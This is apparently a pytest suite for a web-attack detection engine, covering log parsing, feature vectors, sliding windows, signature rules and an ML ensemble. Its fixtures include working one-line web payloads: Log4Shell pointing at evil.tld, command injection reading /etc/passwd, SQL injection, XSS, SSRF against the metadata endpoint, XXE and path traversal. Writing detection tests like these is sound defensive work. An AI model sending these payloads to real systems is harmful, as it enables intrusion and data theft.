"""Engine B — parser, 35 features, sliding windows, CRS rules, ONNX ensemble."""
from __future__ import annotations

import asyncio
import json
from datetime import datetime, timezone

import numpy as np
import pytest

from app.engines.web.detector import WebDetector
from app.engines.web.features import FEATURE_NAMES, build_vector, shannon
from app.engines.web.geoip import GeoIPResolver
from app.engines.web.log_parser import HttpRequest, parse_line, split_uri
from app.engines.web.rules import RuleEngine
from app.engines.web.window import MemoryWindow, RedisWindow, WindowStats

LINE = ('203.0.113.9 - - [30/Nov/2026:10:15:32 +0000] "GET /search?q=%27%20OR%201%3D1--%20 HTTP/1.1" 200 512 '
        '"-" "sqlmap/1.8.11#stable (https://sqlmap.org)"')


def req(uri: str, ua: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0", status: int = 200,
        method: str = "GET", ip: str = "198.51.100.7", body: str = "") -> HttpRequest:
    p, q = split_uri(uri)
    return HttpRequest(ip, datetime(2026, 11, 30, 10, tzinfo=timezone.utc), method, p, q, "HTTP/1.1", status, 1234,
                       user_agent=ua, body=body)


def test_parse_combined_line():
    r = parse_line(LINE)
    assert r and r.source_ip == "203.0.113.9" and r.method == "GET" and r.path == "/search"
    assert r.query.startswith("q=") and r.status == 200 and r.response_size == 512 and "sqlmap" in r.user_agent
    assert parse_line("garbage") is None
    tls = parse_line('1.2.3.4 - - [30/Nov/2026:10:15:32 +0000] "\\x16\\x03\\x01" 400 157 "-" "-"')
    assert tls and tls.status == 400


def test_35_features():
    assert len(FEATURE_NAMES) == 35 and len(set(FEATURE_NAMES)) == 35
    vec, d = build_vector(parse_line(LINE), WindowStats(), GeoIPResolver(None).lookup("203.0.113.9"))
    assert vec.shape == (35,) and vec.dtype == np.float32
    assert d["is_known_scanner"] == 1 and d["has_encoded_chars"] == 1 and d["attack_token_count"] >= 1
    assert d["status_class"] == 2 and d["hour_of_day"] == 10
    assert shannon("aaaa") == 0 and shannon("ab") == pytest.approx(1.0)
    _, d2 = build_vector(req("/a/%252e%252e/etc"), WindowStats(), GeoIPResolver(None).lookup("10.0.0.1"))
    assert d2["has_double_encoding"] == 1 and d2["is_private_ip"] == 1


def test_geoip_offline_fallback():
    g = GeoIPResolver(None)
    assert g.mode == "offline"
    assert g.lookup("192.168.1.5").is_private and g.lookup("8.8.8.8").country == "??"
    assert g.lookup("8.8.8.8").is_hosting == g.lookup("8.8.8.8").is_hosting   # deterministic


def test_memory_window_slides():
    w = MemoryWindow(60)
    for i in range(10):
        s = w.observe("1.1.1.1", 1000 + i, f"/p{i % 3}", 404 if i % 2 else 200, "GET")
    assert s.request_count == 10 and s.unique_paths == 3 and s.error_4xx_rate == pytest.approx(0.5)
    s = w.observe("1.1.1.1", 1200, "/x", 200, "POST")
    assert s.request_count == 1 and s.post_ratio == 1.0


def test_redis_window_matches_memory():
    fakeredis = pytest.importorskip("fakeredis")

    async def run():
        r = fakeredis.FakeAsyncRedis(decode_responses=True)
        rw, mw = RedisWindow(r, 60), MemoryWindow(60)
        for i in range(25):
            a = await rw.aobserve("9.9.9.9", 5000 + i * 0.5, f"/x{i % 4}", 500 if i % 5 == 0 else 200, "GET")
            b = mw.observe("9.9.9.9", 5000 + i * 0.5, f"/x{i % 4}", 500 if i % 5 == 0 else 200, "GET")
        assert a.as_dict() == pytest.approx(b.as_dict())
    asyncio.run(run())


ATTACKS = {
    "LOG4SHELL": "/?x=${jndi:ldap://evil.tld/a}",
    "COMMAND_INJECTION": "/ping?host=127.0.0.1;cat%20/etc/passwd",
    "SQL_INJECTION": "/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
    "XSS": "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
    "LFI_RFI": "/index.php?page=php://filter/convert.base64-encode/resource=index.php",
    "PATH_TRAVERSAL": "/download?file=../../../../etc/passwd",
    "SSRF": "/fetch?url=http://169.254.169.254/latest/meta-data/",
    "CRLF_INJECTION": "/r?to=/home%0d%0aSet-Cookie:%20a=b",
    "OPEN_REDIRECT": "/login?next=https://evil-phish.tld/login",
    "DOUBLE_ENCODING": "/files/%252e%252e%252fetc%252fpasswd",
    "XXE": "/import?xml=%3C!DOCTYPE%20r%20[%3C!ENTITY%20x%20SYSTEM%20%22file:///etc/passwd%22%3E]%3E",
    "SENSITIVE_FILE_PROBE": "/.git/config",
}


@pytest.mark.parametrize("name,uri", list(ATTACKS.items()))
def test_rules_detect_attacks(name, uri):
    names = {m.name for m in RuleEngine().evaluate(req(uri))}
    assert name in names, names


def test_rules_scanner_ua_and_thresholds():
    eng = RuleEngine(rate_threshold=100, error_rate_threshold=0.5, error_min_requests=10)
    assert "SCANNER_UA" in {m.name for m in eng.evaluate(req("/", ua="Mozilla/5.00 (Nikto/2.5.0)"))}
    ws = WindowStats(request_count=150, error_4xx_rate=0.8, unique_paths=140)
    names = {m.name for m in eng.evaluate(req("/a"), ws)}
    assert {"RATE_ANOMALY", "HIGH_ERROR_RATE"} <= names


@pytest.mark.parametrize("uri", ["/", "/search?q=O%27Reilly+media", "/search?q=select+a+size",
                                 "/static/js/app.min.js", "/products/shoes/123?utm_source=newsletter",
                                 "/blog/2025/03/union-jack-flag", "/api/v1/items?page=2&limit=20&category=books"])
def test_rules_no_false_positive_on_hard_negatives(uri):
    assert RuleEngine().evaluate(req(uri)) == []


def test_all_rules_have_mitre():
    for r in RuleEngine().catalogue():
        assert r["mitre"] and all(t.startswith("T") for t in r["mitre"])
    assert len([r for r in RuleEngine().catalogue() if r["kind"] == "signature"]) >= 12


def test_ensemble_scores_attacks_above_benign(web_model_dir):
    det = WebDetector(web_model_dir)
    assert det.ensemble is not None
    benign = [req(u) for u in ("/", "/products/books/42", "/static/css/site.css", "/search?q=red+shoes")]
    attack = [req(u, ua="sqlmap/1.8") for u in ATTACKS.values()]
    out = asyncio.run(det.analyze_batch(benign + attack))
    b, a = out[:len(benign)], out[len(benign):]
    assert max(d.threat_score for d in b) < 0.5
    assert min(d.threat_score for d in a) >= 0.5
    assert all(d.severity in ("MEDIUM", "HIGH", "CRITICAL") for d in a)
    for d in a:
        assert set(d.components) >= {"ae", "rf", "if"} and d.mitre
    ev = a[0].to_event()
    assert ev["layer"] == "web_http" and len(ev["raw_details"]["features"]) == 35
    json.dumps(ev["raw_details"], default=str)


def test_model_metadata_passes_gate(web_model_dir):
    from app.ml.train import load_metadata
    m = load_metadata(web_model_dir)
    assert m["gate"]["passed"] and m["metrics"]["ensemble"]["f1"] >= 0.80 and m["metrics"]["ensemble"]["pr_auc"] >= 0.85
    assert m["splits"]["grouped_by"] == "source_ip"
    assert m["metrics"]["onnx_parity_max_abs_diff_rf"] < 1e-3
    assert abs(sum(m["weights"].values()) - 1.0) < 1e-6 and min(m["weights"].values()) >= 0.1 - 1e-9


@pytest.mark.slow
def test_small_training_run_is_leak_free(tmp_path):
    from app.ml.train import train
    res = train(tmp_path, n_benign_sessions=160, n_attack_sessions=70, seed=3)
    assert res["dataset"]["rows_after_dedup"] <= res["dataset"]["rows_before_dedup"]
    assert set(res["metrics"]) >= {"ensemble", "ae", "rf", "if", "recall_by_kind"}
    assert (tmp_path / res["version"] / "ae.onnx").exists()


@pytest.mark.slow
def test_leave_one_family_out_run(tmp_path):
    from app.ml.dataset import build
    from app.ml.train import train
    ds = build(seed=4, n_benign_sessions=160, n_attack_sessions=90)
    res = train(tmp_path, seed=4, dataset=ds, exclude_kinds=("sqli", "xss", "cmdi", "scanner"))
    h = res["metrics"]["holdout"]
    assert not res["promoted"] and not (tmp_path / "current.json").exists()   # experiments never go live
    assert h["n_heldout"] > 0
    for d in ("rf", "ae", "if", "ensemble_fixed", "ensemble_learned"):
        assert 0 <= h[d]["recall_heldout"] <= 1 and 0 <= h[d]["fpr_benign"] <= 1
    assert h["weights_fixed"] == {"ae": 0.4, "rf": 0.4, "if": 0.2}


CSIC_NORMAL = """GET http://localhost:8080/tienda1/index.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Host: localhost:8080
Connection: close


GET http://localhost:8080/tienda1/index.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Connection: close


POST http://localhost:8080/tienda1/publico/anadir.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Content-Type: application/x-www-form-urlencoded
Content-Length: 28

id=2&nombre=Jamon&cantidad=1
"""
CSIC_ANOM = """POST http://localhost:8080/tienda1/publico/anadir.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Content-Length: 40

id=2&cantidad=%27%3B+DROP+TABLE+usuarios
"""


def test_csic_raw_loader_dedups_and_hides_status(tmp_path):
    from app.ml.dataset import CSIC_STATS, load_csic
    (tmp_path / "normalTrafficTraining.txt").write_text(CSIC_NORMAL, encoding="latin-1")
    (tmp_path / "anomalousTrafficTest.txt").write_text(CSIC_ANOM, encoding="latin-1")
    rows = load_csic(tmp_path)
    assert CSIC_STATS["raw_requests"] == 4 and CSIC_STATS["exact_duplicates_removed"] == 1 and len(rows) == 3
    post = [r for r in rows if r.req.method == "POST" and r.label == 1][0]
    assert post.req.path == "/tienda1/publico/anadir.jsp" and "DROP" in post.req.body
    assert {r.req.status for r in rows} == {200}          # no label leakage through status codes
    _, d = build_vector(post.req, WindowStats(), GeoIPResolver(None).lookup(post.req.source_ip))
    assert d["query_param_count"] == 2 and d["attack_token_count"] >= 1   # form body counted as parameters


def test_learned_weights_favor_informative_model_and_respect_floor():
    from app.ml.train import _learn_weights
    rng = np.random.default_rng(0)
    y = rng.integers(0, 2, 2000)
    comp = {"rf": np.clip(y * 0.8 + rng.normal(0, 0.15, 2000), 0, 1),   # informative
            "ae": rng.random(2000), "if": rng.random(2000)}             # pure noise
    w = _learn_weights(y, comp)
    assert abs(sum(w.values()) - 1) < 1e-6 and min(w.values()) >= 0.1 - 1e-9
    assert w["rf"] == max(w.values()) and w["rf"] >= 0.7
    assert _learn_weights(np.zeros(10, int), comp) == {"ae": 0.4, "rf": 0.4, "if": 0.2}   # one class -> spec
